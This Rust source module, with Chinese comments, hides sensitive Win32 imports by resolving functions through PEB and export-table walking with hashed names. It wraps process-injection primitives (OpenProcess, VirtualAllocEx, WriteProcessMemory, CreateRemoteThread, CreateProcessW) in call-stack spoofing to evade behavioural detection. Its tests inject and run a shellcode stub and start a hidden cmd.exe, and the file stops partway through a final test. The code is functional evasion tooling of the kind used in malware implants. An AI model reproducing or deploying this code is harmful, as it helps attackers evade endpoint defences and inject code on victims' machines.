//! 运行期 API 解析：PEB → Ldr 模块（名字哈希）→ 导出表（函数名哈希）→ 函数指针。
//!
//! 目的只是把敏感 Win32/NT 函数名从静态导入表里拿走；哈希不是加密，模块/导出
//! 遍历本身也会被行为检测看到。所有解析只缓存成功结果，失败下次仍可重试。
//!
//! # Safety
//!
//! 本模块的 `unsafe fn` 都是对应 Win32 导出的薄封装：调用方必须满足该 API
//! 对句柄、缓冲区、长度和指针生命周期的要求；函数指针解析失败时返回零值。

#![allow(unsafe_code)]
#![allow(clippy::missing_safety_doc, clippy::not_unsafe_ptr_arg_deref)]

use std::collections::HashMap;
use std::ffi::c_void;
use std::sync::{LazyLock, Mutex};

use windows_sys::Win32::Foundation::HANDLE;
use windows_sys::Win32::Security::SECURITY_ATTRIBUTES;
use windows_sys::Win32::System::Diagnostics::ToolHelp::PROCESSENTRY32W;
use windows_sys::Win32::System::Threading::{PROCESS_INFORMATION, STARTUPINFOW};

use crate::strhash::fnv1a64 as hash_name;

/// `PEB.Ldr` 在 x64 下的偏移。
const PEB_LDR_OFFSET: usize = 0x18;
/// `PEB_LDR_DATA.InMemoryOrderModuleList` 的偏移。
const LDR_IN_MEMORY_ORDER_OFFSET: usize = 0x20;
/// `LDR_DATA_TABLE_ENTRY.InMemoryOrderLinks` 的偏移。
const ENTRY_IN_MEMORY_LINKS_OFFSET: usize = 0x10;
/// `LDR_DATA_TABLE_ENTRY.DllBase` 的偏移。
const ENTRY_DLL_BASE_OFFSET: usize = 0x30;
/// `LDR_DATA_TABLE_ENTRY.BaseDllName`（UNICODE_STRING）的偏移。
const ENTRY_BASE_NAME_OFFSET: usize = 0x58;
/// UNICODE_STRING.Buffer 相对其结构起点的偏移。
const UNICODE_STRING_BUFFER_OFFSET: usize = 0x08;
/// 最多遍历的已加载模块数，避免链表损坏时死循环。
const MAX_MODULES: usize = 512;
/// 模块名 UTF-16 码元上限（长路径不会超过这个量级）。
const MAX_MODULE_NAME_UNITS: usize = 260;
/// 导出名最大字节数。
const MAX_EXPORT_NAME_BYTES: usize = 256;
/// 转发字符串最大字节数。
const MAX_FORWARDER_BYTES: usize = 256;
/// 转发链最大深度，防止异常导出表导致无限递归。
const MAX_FORWARD_DEPTH: u8 = 8;
/// MZ 头魔数。
const DOS_MZ: u16 = 0x5A4D;
/// PE 签名。
const NT_SIGNATURE: u32 = 0x0000_4550;
/// DOS 头 `e_lfanew` 偏移。
const DOS_LFANEW_OFFSET: usize = 0x3C;
/// `e_lfanew` 的合理上限（16 MiB），避免损坏头导致越界读。
const MAX_E_LFANEW: usize = 0x0100_0000;
/// PE32+ 可选头里导出目录 RVA 的偏移。
const EXPORT_DIR_RVA_OFFSET: usize = 0x88;
/// 导出目录 Size 字段偏移（DataDirectory[0].Size）。
const EXPORT_DIR_SIZE_OFFSET: usize = 0x8C;
/// IMAGE_EXPORT_DIRECTORY.NumberOfNames 偏移。
const EXPORT_NUMBER_OF_NAMES_OFFSET: usize = 24;
/// IMAGE_EXPORT_DIRECTORY.AddressOfFunctions 偏移。
const EXPORT_ADDRESS_OF_FUNCTIONS_OFFSET: usize = 28;
/// IMAGE_EXPORT_DIRECTORY.AddressOfNames 偏移。
const EXPORT_ADDRESS_OF_NAMES_OFFSET: usize = 32;
/// IMAGE_EXPORT_DIRECTORY.AddressOfNameOrdinals 偏移。
const EXPORT_ADDRESS_OF_ORDINALS_OFFSET: usize = 36;
/// 导出名数量上限（防御性，正常 ntdll/kernel32 远小于此）。
const MAX_EXPORT_NAMES: usize = 65_536;

/// 解析器需要的模块；每个变体对应一个编译期哈希。
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Module {
    /// `kernel32.dll`
    Kernel32,
    /// `kernelbase.dll`
    KernelBase,
    /// `ntdll.dll`
    Ntdll,
}

impl Module {
    /// 模块名（小写 ASCII）的 FNV-1a 64 哈希。
    fn hash(self) -> u64 {
        const KERNEL32: u64 = hash_name(b"kernel32.dll");
        const KERNELBASE: u64 = hash_name(b"kernelbase.dll");
        const NTDLL: u64 = hash_name(b"ntdll.dll");
        match self {
            Self::Kernel32 => KERNEL32,
            Self::KernelBase => KERNELBASE,
            Self::Ntdll => NTDLL,
        }
    }
}

type GetModuleHandleAFn = unsafe extern "system" fn(*const u8) -> *mut c_void;
type GetModuleHandleWFn = unsafe extern "system" fn(*const u16) -> *mut c_void;
type LoadLibraryAFn = unsafe extern "system" fn(*const u8) -> *mut c_void;
type LoadLibraryWFn = unsafe extern "system" fn(*const u16) -> *mut c_void;
type FreeLibraryFn = unsafe extern "system" fn(*mut c_void) -> i32;
type GetProcAddressFn = unsafe extern "system" fn(
    *mut c_void,
    *const u8,
) -> Option<unsafe extern "system" fn() -> isize>;
type VirtualAllocFn = unsafe extern "system" fn(*const c_void, usize, u32, u32) -> *mut c_void;
type VirtualProtectFn = unsafe extern "system" fn(*const c_void, usize, u32, *mut u32) -> i32;
type VirtualFreeFn = unsafe extern "system" fn(*mut c_void, usize, u32) -> i32;
type VirtualAllocExFn =
    unsafe extern "system" fn(HANDLE, *const c_void, usize, u32, u32) -> *mut c_void;
type VirtualProtectExFn =
    unsafe extern "system" fn(HANDLE, *const c_void, usize, u32, *mut u32) -> i32;
type WriteProcessMemoryFn =
    unsafe extern "system" fn(HANDLE, *const c_void, *const c_void, usize, *mut usize) -> i32;
type OpenProcessFn = unsafe extern "system" fn(u32, i32, u32) -> HANDLE;
type CreateRemoteThreadFn = unsafe extern "system" fn(
    HANDLE,
    *const SECURITY_ATTRIBUTES,
    usize,
    Option<unsafe extern "system" fn(*mut c_void) -> u32>,
    *const c_void,
    u32,
    *mut u32,
) -> HANDLE;
type CreateProcessWFn = unsafe extern "system" fn(
    *const u16,
    *mut u16,
    *const SECURITY_ATTRIBUTES,
    *const SECURITY_ATTRIBUTES,
    i32,
    u32,
    *const c_void,
    *const u16,
    *const STARTUPINFOW,
    *mut PROCESS_INFORMATION,
) -> i32;
type CreateToolhelp32SnapshotFn = unsafe extern "system" fn(u32, u32) -> HANDLE;
type Process32FirstWFn = unsafe extern "system" fn(HANDLE, *mut PROCESSENTRY32W) -> i32;
type Process32NextWFn = unsafe extern "system" fn(HANDLE, *mut PROCESSENTRY32W) -> i32;
type GlobalAllocFn = unsafe extern "system" fn(u32, usize) -> *mut c_void;
type GlobalLockFn = unsafe extern "system" fn(*mut c_void) -> *mut c_void;
type GlobalUnlockFn = unsafe extern "system" fn(*mut c_void) -> i32;

/// 成功解析的 `(模块哈希, 函数哈希) → 地址` 缓存。
static EXPORT_CACHE: LazyLock<Mutex<HashMap<(u64, u64), usize>>> =
    LazyLock::new(|| Mutex::new(HashMap::new()));

/// 读取 `GS:[0x60]` 指向的当前进程 PEB。
fn read_peb() -> *const u8 {
    let peb: *const u8;
    // SAFETY: 只读取当前线程的 TEB/PEB 只读指针，不修改寄存器可见状态。
    unsafe {
        core::arch::asm!("mov {}, gs:[0x60]", out(reg) peb);
    }
    peb
}

/// 读取一个当前进程已加载模块的基址；找不到返回 `None`。
pub fn module_base(module: Module) -> Option<*const u8> {
    // SAFETY: PEB/Ldr 由内核维护，读取前对每个可能为空的指针都做了检查。
    unsafe { module_base_by_hash(module.hash()) }
}

/// 按模块名哈希查已加载模块；`PEB` 链表缺失或损坏时返回 `None`。
unsafe fn module_base_by_hash(target_hash: u64) -> Option<*const u8> {
    let peb = read_peb();
    if peb.is_null() {
        return None;
    }
    let ldr = unsafe { *(peb.add(PEB_LDR_OFFSET) as *const *const u8) };
    if ldr.is_null() {
        return None;
    }
    let head = unsafe { ldr.add(LDR_IN_MEMORY_ORDER_OFFSET) };
    let mut current = unsafe { *(head as *const *const u8) };
    let mut visited = 0usize;
    while !current.is_null() && current != head && visited < MAX_MODULES {
        let entry = unsafe { current.sub(ENTRY_IN_MEMORY_LINKS_OFFSET) };
        let base = unsafe { *(entry.add(ENTRY_DLL_BASE_OFFSET) as *const *const u8) };
        let name_length = unsafe { *(entry.add(ENTRY_BASE_NAME_OFFSET) as *const u16) } as usize;
        let name_buffer = unsafe {
            *(entry.add(ENTRY_BASE_NAME_OFFSET + UNICODE_STRING_BUFFER_OFFSET) as *const *const u16)
        };
        if !base.is_null()
            && !name_buffer.is_null()
            && name_length > 0
            && name_length <= MAX_MODULE_NAME_UNITS * 2
            && name_length % 2 == 0
            && let Some(name_hash) = hash_utf16_module_name(name_buffer, name_length)
            && name_hash == target_hash
        {
            return Some(base);
        }
        current = unsafe { *(current as *const *const u8) };
        visited += 1;
    }
    None
}

/// 计算 UTF-16 模块名（ASCII 小写）的 FNV-1a 哈希。
unsafe fn hash_utf16_module_name(units: *const u16, byte_len: usize) -> Option<u64> {
    let count = byte_len / 2;
    if count == 0 || count > MAX_MODULE_NAME_UNITS {
        return None;
    }
    let mut buffer = [0u8; MAX_MODULE_NAME_UNITS];
    for (index, slot) in buffer.iter_mut().enumerate().take(count) {
        let unit = unsafe { *units.add(index) };
        if unit > u16::from(u8::MAX) {
            return None;
        }
        let byte = if unit <= u16::from(b'Z') && unit >= u16::from(b'A') {
            (unit as u8).wrapping_add(32)
        } else {
            unit as u8
        };
        *slot = byte;
    }
    Some(hash_name(&buffer[..count]))
}

/// 解析指定模块的一个导出函数；只缓存成功结果。
pub fn export(module: Module, function_hash: u64) -> Option<*const c_void> {
    let module_hash = module.hash();
    let key = (module_hash, function_hash);
    if let Some(pointer) =
        EXPORT_CACHE.lock().unwrap_or_else(|poisoned| poisoned.into_inner()).get(&key)
    {
        return Some(*pointer as *const c_void);
    }
    let base = unsafe { module_base_by_hash(module_hash) }?;
    let pointer = unsafe { resolve_in_module(base, function_hash, 0) }?;
    EXPORT_CACHE
        .lock()
        .unwrap_or_else(|poisoned| poisoned.into_inner())
        .insert(key, pointer as usize);
    Some(pointer)
}

/// 从一个已加载模块解析导出，必要时跟随转发导出。
unsafe fn resolve_in_module(
    base: *const u8,
    function_hash: u64,
    depth: u8,
) -> Option<*const c_void> {
    if depth > MAX_FORWARD_DEPTH {
        return None;
    }
    if unsafe { *(base as *const u16) } != DOS_MZ {
        return None;
    }
    let e_lfanew = unsafe { *(base.add(DOS_LFANEW_OFFSET) as *const i32) };
    if e_lfanew < 0 || e_lfanew as usize > MAX_E_LFANEW {
        return None;
    }
    let nt = unsafe { base.add(e_lfanew as usize) };
    if unsafe { *(nt as *const u32) } != NT_SIGNATURE {
        return None;
    }
    let export_rva = unsafe { *(nt.add(EXPORT_DIR_RVA_OFFSET) as *const u32) } as usize;
    let export_size = unsafe { *(nt.add(EXPORT_DIR_SIZE_OFFSET) as *const u32) } as usize;
    if export_rva == 0 || export_size == 0 {
        return None;
    }
    let exp_dir = unsafe { base.add(export_rva) };
    let number_of_names =
        unsafe { *(exp_dir.add(EXPORT_NUMBER_OF_NAMES_OFFSET) as *const u32) } as usize;
    if number_of_names == 0 || number_of_names > MAX_EXPORT_NAMES {
        return None;
    }
    let functions = unsafe {
        base.add(*(exp_dir.add(EXPORT_ADDRESS_OF_FUNCTIONS_OFFSET) as *const u32) as usize)
            as *const u32
    };
    let names = unsafe {
        base.add(*(exp_dir.add(EXPORT_ADDRESS_OF_NAMES_OFFSET) as *const u32) as usize)
            as *const u32
    };
    let ordinals = unsafe {
        base.add(*(exp_dir.add(EXPORT_ADDRESS_OF_ORDINALS_OFFSET) as *const u32) as usize)
            as *const u16
    };
    for index in 0..number_of_names {
        let name_rva = unsafe { *(names.add(index)) } as usize;
        let name = unsafe { read_cstr_bytes(base.add(name_rva), MAX_EXPORT_NAME_BYTES) }?;
        if hash_name(name) != function_hash {
            continue;
        }
        let ordinal = unsafe { *(ordinals.add(index)) } as usize;
        let function_rva = unsafe { *(functions.add(ordinal)) } as usize;
        if function_rva >= export_rva && function_rva < export_rva + export_size {
            let forwarder =
                unsafe { read_cstr_bytes(base.add(function_rva), MAX_FORWARDER_BYTES) }?;
            return unsafe { follow_forwarder(forwarder, depth + 1) };
        }
        return Some(unsafe { base.add(function_rva) } as *const c_void);
    }
    None
}

/// 读取以 NUL 结尾、长度有上限的 ASCII 字节串。
unsafe fn read_cstr_bytes<'a>(pointer: *const u8, max_len: usize) -> Option<&'a [u8]> {
    if pointer.is_null() {
        return None;
    }
    let mut len = 0usize;
    while len < max_len {
        if unsafe { *pointer.add(len) } == 0 {
            return Some(unsafe { std::slice::from_raw_parts(pointer, len) });
        }
        len += 1;
    }
    None
}

/// 跟随 `DLL.Function` 形式的转发导出。
unsafe fn follow_forwarder(forwarder: &[u8], depth: u8) -> Option<*const c_void> {
    let dot = forwarder.iter().rposition(|byte| *byte == b'.')?;
    let module_part = &forwarder[..dot];
    let function_part = &forwarder[dot + 1..];
    if module_part.is_empty() || function_part.is_empty() {
        return None;
    }
    let mut module_name = Vec::with_capacity(module_part.len() + 4);
    module_name.extend(module_part.iter().map(|byte| byte.to_ascii_lowercase()));
    let has_dll_suffix = module_name.len() >= 4
        && module_name[module_name.len() - 4..].eq_ignore_ascii_case(b".dll");
    if !has_dll_suffix {
        module_name.extend_from_slice(b".dll");
    }
    let target_base = unsafe { module_base_by_hash(hash_name(&module_name)) }?;
    unsafe { resolve_in_module(target_base, hash_name(function_part), depth) }
}

/// 取一个 kernel32 函数的类型化指针（只接受已存在的导出）。
fn kernel32_function<F: Copy>(function_hash: u64) -> Option<F> {
    let pointer = export(Module::Kernel32, function_hash)?;
    debug_assert_eq!(std::mem::size_of::<F>(), std::mem::size_of::<*const c_void>());
    // SAFETY: 函数指针与 *const c_void 都是指针大小；调用方用正确的签名类型读取。
    Some(unsafe { std::mem::transmute_copy(&pointer) })
}

/// 动态解析并调用 `GetModuleHandleA`；无法解析时返回空句柄。
pub fn get_module_handle_a(name: *const u8) -> *mut c_void {
    const HASH: u64 = hash_name(b"GetModuleHandleA");
    let Some(function) = kernel32_function::<GetModuleHandleAFn>(HASH) else {
        return std::ptr::null_mut();
    };
    // 高风险 Win32（模块探测）：先用 uwd 合成栈调用，失败才回落直接调用。
    match uwd::spoof!(function as *mut c_void, name as usize) {
        Ok(value) => value,
        // SAFETY: 调用方传入以 NUL 结尾的模块名；函数签名取自 Win32 导出。
        Err(_) => unsafe { function(name) },
    }
}

/// 动态解析并调用 `GetModuleHandleW`；无法解析时返回空句柄。
pub fn get_module_handle_w(name: *const u16) -> *mut c_void {
    const HASH: u64 = hash_name(b"GetModuleHandleW");
    let Some(function) = kernel32_function::<GetModuleHandleWFn>(HASH) else {
        return std::ptr::null_mut();
    };
    // 高风险 Win32（模块探测）：先用 uwd 合成栈调用，失败才回落直接调用。
    match uwd::spoof!(function as *mut c_void, name as usize) {
        Ok(value) => value,
        // SAFETY: 调用方传入以 NUL 结尾的 UTF-16 模块名，或空指针。
        Err(_) => unsafe { function(name) },
    }
}

/// 动态解析并调用 `LoadLibraryA`；无法解析时返回空句柄。
pub fn load_library_a(name: *const u8) -> *mut c_void {
    const HASH: u64 = hash_name(b"LoadLibraryA");
    let Some(function) = kernel32_function::<LoadLibraryAFn>(HASH) else {
        return std::ptr::null_mut();
    };
    // 高风险 Win32：先用 uwd 合成栈调用，失败才回落直接调用。
    match uwd::spoof!(function as *mut c_void, name as usize) {
        Ok(value) => value,
        // SAFETY: 调用方传入以 NUL 结尾的模块名。
        Err(_) => unsafe { function(name) },
    }
}

/// 动态解析并调用 `LoadLibraryW`；无法解析时返回空句柄。
pub fn load_library_w(name: *const u16) -> *mut c_void {
    const HASH: u64 = hash_name(b"LoadLibraryW");
    let Some(function) = kernel32_function::<LoadLibraryWFn>(HASH) else {
        return std::ptr::null_mut();
    };
    // 高风险 Win32：先用 uwd 合成栈调用，失败才回落直接调用。
    match uwd::spoof!(function as *mut c_void, name as usize) {
        Ok(value) => value,
        // SAFETY: 调用方传入以 NUL 结尾的 UTF-16 模块路径。
        Err(_) => unsafe { function(name) },
    }
}

/// 动态解析并调用 `FreeLibrary`；无法解析或失败时返回 0。
pub fn free_library(module: *mut c_void) -> i32 {
    const HASH: u64 = hash_name(b"FreeLibrary");
    let Some(function) = kernel32_function::<FreeLibraryFn>(HASH) else {
        return 0;
    };
    // SAFETY: module 必须是当前进程已加载的模块句柄。
    unsafe { function(module) }
}

/// 动态解析并调用 `GetProcAddress`；无法解析时返回 `None`。
pub fn get_proc_address(
    module: *mut c_void,
    name: *const u8,
) -> Option<unsafe extern "system" fn() -> isize> {
    const HASH: u64 = hash_name(b"GetProcAddress");
    let function = kernel32_function::<GetProcAddressFn>(HASH)?;
    // SAFETY: 模块句柄与导出名由调用方按 Win32 契约提供。
    unsafe { function(module, name) }
}

/// 动态解析并调用 `VirtualAlloc`；解析失败返回空指针。
pub unsafe fn virtual_alloc(
    address: *const c_void,
    size: usize,
    allocation_type: u32,
    protect: u32,
) -> *mut c_void {
    const HASH: u64 = hash_name(b"VirtualAlloc");
    let Some(function) = kernel32_function::<VirtualAllocFn>(HASH) else {
        return std::ptr::null_mut();
    };
    unsafe { function(address, size, allocation_type, protect) }
}

/// 动态解析并调用 `VirtualProtect`；解析失败返回 0。
pub unsafe fn virtual_protect(
    address: *const c_void,
    size: usize,
    new_protect: u32,
    old_protect: *mut u32,
) -> i32 {
    const HASH: u64 = hash_name(b"VirtualProtect");
    let Some(function) = kernel32_function::<VirtualProtectFn>(HASH) else {
        return 0;
    };
    unsafe { function(address, size, new_protect, old_protect) }
}

/// 动态解析并调用 `VirtualFree`；解析失败返回 0。
pub unsafe fn virtual_free(address: *mut c_void, size: usize, free_type: u32) -> i32 {
    const HASH: u64 = hash_name(b"VirtualFree");
    let Some(function) = kernel32_function::<VirtualFreeFn>(HASH) else {
        return 0;
    };
    unsafe { function(address, size, free_type) }
}

/// 动态解析并调用 `VirtualAllocEx`；解析失败返回空指针。
pub unsafe fn virtual_alloc_ex(
    process: HANDLE,
    address: *const c_void,
    size: usize,
    allocation_type: u32,
    protect: u32,
) -> *mut c_void {
    const HASH: u64 = hash_name(b"VirtualAllocEx");
    let Some(function) = kernel32_function::<VirtualAllocExFn>(HASH) else {
        return std::ptr::null_mut();
    };
    // 高风险 Win32：先用 uwd 合成栈调用，失败才回落直接调用。
    match uwd::spoof!(
        function as *mut c_void,
        process as usize,
        address as usize,
        size,
        allocation_type as usize,
        protect as usize
    ) {
        Ok(value) => value,
        Err(_) => unsafe { function(process, address, size, allocation_type, protect) },
    }
}

/// 动态解析并调用 `VirtualProtectEx`；解析失败返回 0。
pub unsafe fn virtual_protect_ex(
    process: HANDLE,
    address: *const c_void,
    size: usize,
    new_protect: u32,
    old_protect: *mut u32,
) -> i32 {
    const HASH: u64 = hash_name(b"VirtualProtectEx");
    let Some(function) = kernel32_function::<VirtualProtectExFn>(HASH) else {
        return 0;
    };
    // 高风险 Win32：先用 uwd 合成栈调用，失败才回落直接调用。
    match uwd::spoof!(
        function as *mut c_void,
        process as usize,
        address as usize,
        size,
        new_protect as usize,
        old_protect as usize
    ) {
        Ok(value) => value as usize as i32,
        Err(_) => unsafe { function(process, address, size, new_protect, old_protect) },
    }
}

/// 动态解析并调用 `WriteProcessMemory`；解析失败返回 0。
pub unsafe fn write_process_memory(
    process: HANDLE,
    base_address: *const c_void,
    buffer: *const c_void,
    size: usize,
    written: *mut usize,
) -> i32 {
    const HASH: u64 = hash_name(b"WriteProcessMemory");
    let Some(function) = kernel32_function::<WriteProcessMemoryFn>(HASH) else {
        return 0;
    };
    // 高风险 Win32：先用 uwd 合成栈调用，失败才回落直接调用。
    match uwd::spoof!(
        function as *mut c_void,
        process as usize,
        base_address as usize,
        buffer as usize,
        size,
        written as usize
    ) {
        Ok(value) => value as usize as i32,
        Err(_) => unsafe { function(process, base_address, buffer, size, written) },
    }
}

/// 动态解析并调用 `OpenProcess`；解析失败返回空句柄。
pub unsafe fn open_process(access: u32, inherit: i32, pid: u32) -> HANDLE {
    const HASH: u64 = hash_name(b"OpenProcess");
    let Some(function) = kernel32_function::<OpenProcessFn>(HASH) else {
        return std::ptr::null_mut();
    };
    // 高风险 Win32：先用 uwd 合成栈调用，失败才回落直接调用。
    match uwd::spoof!(function as *mut c_void, access as usize, inherit as usize, pid as usize) {
        Ok(value) => value,
        Err(_) => unsafe { function(access, inherit, pid) },
    }
}

/// 动态解析并调用 `CreateRemoteThread`；解析失败返回空句柄。
pub unsafe fn create_remote_thread(
    process: HANDLE,
    attributes: *const SECURITY_ATTRIBUTES,
    stack_size: usize,
    start_address: Option<unsafe extern "system" fn(*mut c_void) -> u32>,
    parameter: *const c_void,
    flags: u32,
    thread_id: *mut u32,
) -> HANDLE {
    const HASH: u64 = hash_name(b"CreateRemoteThread");
    let Some(function) = kernel32_function::<CreateRemoteThreadFn>(HASH) else {
        return std::ptr::null_mut();
    };
    // 高风险 Win32：先用 uwd 合成栈调用，失败才回落直接调用。
    match uwd::spoof!(
        function as *mut c_void,
        process as usize,
        attributes as usize,
        stack_size,
        start_address.map_or(0usize, |start| start as usize),
        parameter as usize,
        flags as usize,
        thread_id as usize
    ) {
        Ok(value) => value,
        Err(_) => unsafe {
            function(process, attributes, stack_size, start_address, parameter, flags, thread_id)
        },
    }
}

/// 动态解析并调用 `CreateProcessW`；解析失败返回 0。
#[allow(clippy::too_many_arguments)]
pub unsafe fn create_process_w(
    application: *const u16,
    command_line: *mut u16,
    process_attributes: *const SECURITY_ATTRIBUTES,
    thread_attributes: *const SECURITY_ATTRIBUTES,
    inherit_handles: i32,
    flags: u32,
    environment: *const c_void,
    current_directory: *const u16,
    startup_info: *const STARTUPINFOW,
    process_info: *mut PROCESS_INFORMATION,
) -> i32 {
    const HASH: u64 = hash_name(b"CreateProcessW");
    let Some(function) = kernel32_function::<CreateProcessWFn>(HASH) else {
        return 0;
    };
    // 高风险 Win32：先用 uwd 合成栈调用，失败才回落直接调用。
    match uwd::spoof!(
        function as *mut c_void,
        application as usize,
        command_line as usize,
        process_attributes as usize,
        thread_attributes as usize,
        inherit_handles as usize,
        flags as usize,
        environment as usize,
        current_directory as usize,
        startup_info as usize,
        process_info as usize
    ) {
        Ok(value) => value as usize as i32,
        Err(_) => unsafe {
            function(
                application,
                command_line,
                process_attributes,
                thread_attributes,
                inherit_handles,
                flags,
                environment,
                current_directory,
                startup_info,
                process_info,
            )
        },
    }
}

/// 动态解析并调用 `CreateToolhelp32Snapshot`；解析失败返回空句柄。
pub unsafe fn create_toolhelp32_snapshot(flags: u32, pid: u32) -> HANDLE {
    const HASH: u64 = hash_name(b"CreateToolhelp32Snapshot");
    let Some(function) = kernel32_function::<CreateToolhelp32SnapshotFn>(HASH) else {
        return std::ptr::null_mut();
    };
    // 高风险 Win32（进程/线程枚举）：先用 uwd 合成栈调用，失败才回落直接调用。
    match uwd::spoof!(function as *mut c_void, flags as usize, pid as usize) {
        Ok(value) => value,
        Err(_) => unsafe { function(flags, pid) },
    }
}

/// 动态解析并调用 `Process32FirstW`；解析失败返回 0。
pub unsafe fn process32_first_w(snapshot: HANDLE, entry: *mut PROCESSENTRY32W) -> i32 {
    const HASH: u64 = hash_name(b"Process32FirstW");
    let Some(function) = kernel32_function::<Process32FirstWFn>(HASH) else {
        return 0;
    };
    // 逐进程循环调用：uwd 每次都会重新解析 kernelbase，开销实测 >20ms/次，
    // 不适合放在枚举循环里，保持直接调用。
    unsafe { function(snapshot, entry) }
}

/// 动态解析并调用 `Process32NextW`；解析失败返回 0。
pub unsafe fn process32_next_w(snapshot: HANDLE, entry: *mut PROCESSENTRY32W) -> i32 {
    const HASH: u64 = hash_name(b"Process32NextW");
    let Some(function) = kernel32_function::<Process32NextWFn>(HASH) else {
        return 0;
    };
    // 逐进程循环调用：uwd 每次都会重新解析 kernelbase，开销实测 >20ms/次，
    // 不适合放在枚举循环里，保持直接调用。
    unsafe { function(snapshot, entry) }
}

/// 动态解析并调用 `GlobalAlloc`；解析失败返回空指针。
pub unsafe fn global_alloc(flags: u32, bytes: usize) -> *mut c_void {
    const HASH: u64 = hash_name(b"GlobalAlloc");
    let Some(function) = kernel32_function::<GlobalAllocFn>(HASH) else {
        return std::ptr::null_mut();
    };
    unsafe { function(flags, bytes) }
}

/// 动态解析并调用 `GlobalLock`；解析失败返回空指针。
pub unsafe fn global_lock(handle: *mut c_void) -> *mut c_void {
    const HASH: u64 = hash_name(b"GlobalLock");
    let Some(function) = kernel32_function::<GlobalLockFn>(HASH) else {
        return std::ptr::null_mut();
    };
    unsafe { function(handle) }
}

/// 动态解析并调用 `GlobalUnlock`；解析失败返回 0。
pub unsafe fn global_unlock(handle: *mut c_void) -> i32 {
    const HASH: u64 = hash_name(b"GlobalUnlock");
    let Some(function) = kernel32_function::<GlobalUnlockFn>(HASH) else {
        return 0;
    };
    unsafe { function(handle) }
}

#[cfg(test)]
mod tests {
    use std::ptr;

    use super::*;

    #[test]
    fn resolves_kernel32_exports_without_static_imports() {
        for name in [
            b"GetModuleHandleA".as_slice(),
            b"VirtualAlloc",
            b"VirtualProtect",
            b"OpenProcess",
            b"CreateProcessW",
        ] {
            let pointer = export(Module::Kernel32, hash_name(name));
            assert!(pointer.is_some(), "failed to resolve {}", String::from_utf8_lossy(name));
        }
    }

    #[test]
    fn module_bases_are_resolvable() {
        for module in [Module::Kernel32, Module::KernelBase, Module::Ntdll] {
            assert!(module_base(module).is_some(), "module {module:?} base missing");
        }
    }

    #[test]
    fn unknown_export_returns_none() {
        assert!(export(Module::Kernel32, hash_name(b"DefinitelyNotARealExport")).is_none());
    }

    #[test]
    fn wrappers_actually_resolve_and_allocate() {
        // 用 VirtualAlloc/Free 做一次真实往返，证明函数指针类型与转发导出都正确。
        const MEM_COMMIT_RESERVE: u32 = 0x0000_3000;
        const PAGE_READWRITE: u32 = 0x04;
        const MEM_RELEASE: u32 = 0x0000_8000;
        let pointer =
            unsafe { virtual_alloc(std::ptr::null(), 0x1000, MEM_COMMIT_RESERVE, PAGE_READWRITE) };
        assert!(!pointer.is_null());
        let freed = unsafe { virtual_free(pointer, 0, MEM_RELEASE) };
        assert_ne!(freed, 0);
    }

    /// F2：LoadLibraryA/W 经 uwd 合成栈调用仍能加载同一模块。
    #[test]
    fn spoofed_load_library_loads_kernel32() {
        let wide: Vec<u16> = "kernel32.dll\0".encode_utf16().collect();
        let by_wide = load_library_w(wide.as_ptr());
        let by_ansi = load_library_a(c"kernel32.dll".as_ptr().cast());
        assert!(!by_wide.is_null(), "uwd-spoofed LoadLibraryW failed");
        assert_eq!(by_wide, by_ansi, "LoadLibraryW/A must return the same module handle");
    }

    /// F2：高风险进程/线程原语经合成栈完成一次自进程 shellcode 往返。
    #[test]
    fn spoofed_remote_primitives_run_shellcode_in_self() {
        use windows_sys::Win32::Foundation::{CloseHandle, HANDLE, WAIT_OBJECT_0};
        use windows_sys::Win32::System::Threading::{GetExitCodeThread, WaitForSingleObject};

        let current = (-1isize) as HANDLE;
        let base = unsafe { virtual_alloc_ex(current, ptr::null(), 0x1000, 0x3000, 0x04) };
        assert!(!base.is_null(), "uwd-spoofed VirtualAllocEx failed");

        // mov eax, 42; ret —— 只依赖寄存器，立即返回退出码 42。
        let shellcode: [u8; 6] = [0xB8, 0x2A, 0x00, 0x00, 0x00, 0xC3];
        let mut written = 0usize;
        let ok = unsafe {
            write_process_memory(
                current,
                base,
                shellcode.as_ptr().cast(),
                shellcode.len(),
                &mut written,
            )
        };
        assert_ne!(ok, 0, "uwd-spoofed WriteProcessMemory failed");
        assert_eq!(written, shellcode.len());

        let mut old = 0u32;
        let ok = unsafe { virtual_protect_ex(current, base, 0x1000, 0x20, &mut old) };
        assert_ne!(ok, 0, "uwd-spoofed VirtualProtectEx failed");

        let start = unsafe {
            core::mem::transmute::<*mut c_void, unsafe extern "system" fn(*mut c_void) -> u32>(base)
        };
        let thread = unsafe {
            create_remote_thread(
                current,
                ptr::null(),
                0,
                Some(start),
                ptr::null(),
                0,
                ptr::null_mut(),
            )
        };
        assert!(!thread.is_null(), "uwd-spoofed CreateRemoteThread failed");

        let wait = unsafe { WaitForSingleObject(thread, 5000) };
        assert_eq!(wait, WAIT_OBJECT_0, "spawned thread did not finish");
        let mut exit_code = 0u32;
        let ok = unsafe { GetExitCodeThread(thread, &mut exit_code) };
        assert_ne!(ok, 0);
        assert_eq!(exit_code, 42, "spawned shellcode did not run to completion");
        let _ = unsafe { CloseHandle(thread) };
        let freed = unsafe { virtual_free(base, 0, 0x8000) };
        assert_ne!(freed, 0, "VirtualFree of the test page failed");
    }

    /// F2：CreateProcessW 经 uwd 合成栈仍能启动并等待一个隐藏子进程退出。
    #[test]
    fn spoofed_create_process_runs_cmd() {
        use windows_sys::Win32::Foundation::{CloseHandle, WAIT_OBJECT_0};
        use windows_sys::Win32::System::Threading::{
            CREATE_NO_WINDOW, PROCESS_INFORMATION, STARTUPINFOW, WaitForSingleObject,
        };

        let mut command: Vec<u16> = "cmd.exe /c exit 0\0".encode_utf16().collect();
        let mut startup: STARTUPINFOW = unsafe { core::mem::zeroed() };
        startup.cb = core::mem::size_of::<STARTUPINFOW>() as u32;
        let mut process_info: PROCESS_INFORMATION = unsafe { core::mem::zeroed() };
        let ok = unsafe {
            create_process_w(
                ptr::null(),
                command.as_mut_ptr(),
                ptr::null(),
                ptr::null(),
                0,
                CREATE_NO_WINDOW,
                ptr::null(),
                ptr::null(),
                &startup,
                &mut process_info,
            )
        };
        assert_ne!(ok, 0, "uwd-spoofed CreateProcessW failed");
        let wait = unsafe { WaitForSingleObject(process_info.hProcess, 5000) };
        assert_eq!(wait, WAIT_OBJECT_0, "spawned cmd.exe did not exit");
        let _ = unsafe { CloseHandle(process_info.hThread) };
        let _ = unsafe { CloseHandle(process_info.hProcess) };
    }

    /// F2：模块探测与 Toolhelp 进程枚举经 uwd 合成栈仍能正确工作。
    #[test]
    fn spoofed_module_handle_and_toolhelp_roundtrip() {
        use std::time::Instant;
